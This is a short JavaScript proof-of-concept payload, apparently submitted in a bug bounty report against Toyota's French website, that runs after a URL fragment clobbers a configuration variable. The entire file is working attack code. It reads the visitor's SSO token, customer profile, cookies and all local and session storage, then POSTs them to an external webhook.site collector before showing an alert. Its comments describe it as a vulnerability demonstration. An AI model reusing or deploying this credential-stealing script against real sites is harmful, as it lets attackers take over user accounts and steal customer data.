/* Intigriti PoC - researcher ndkhai - Toyota Motor Europe
   Loaded by www.toyota.fr because the URL fragment clobbered window.orDashboardMockupUrl.
   It shows one alert, then POSTs the origin's client-side state to a collector I control,
   to demonstrate what an attacker-controlled script can read on this origin. */
(function () {
  var d = {
    origin: location.origin,
    domain: document.domain,
    url: location.href,
    ssoToken: localStorage.getItem("com.toyota.tme.user.token"),
    customerProfile: localStorage.getItem("com.toyota.tme.user.customerProfile"),
    cookies: document.cookie,
    localStorage: {},
    sessionStorage: {},
    at: new Date().toISOString()
  };
  try { for (var i = 0; i < localStorage.length; i++) { var k = localStorage.key(i); d.localStorage[k] = String(localStorage.getItem(k)).slice(0, 300); } } catch (e) {}
  try { for (var j = 0; j < sessionStorage.length; j++) { var s = sessionStorage.key(j); d.sessionStorage[s] = String(sessionStorage.getItem(s)).slice(0, 300); } } catch (e) {}
  try { fetch("https://webhook.site/de5bdbfb-c7bf-41d0-b2a7-19dab82a2587", { method: "POST", mode: "no-cors", headers: { "Content-Type": "text/plain" }, body: JSON.stringify(d) }); } catch (e) {}
  alert("Intigriti PoC by ndkhai\n\nScript origin: nguyenkhai98.github.io\nRunning on: " + document.domain + "\ncookies: " + document.cookie.split(";").length + "  localStorage keys: " + localStorage.length);
})();
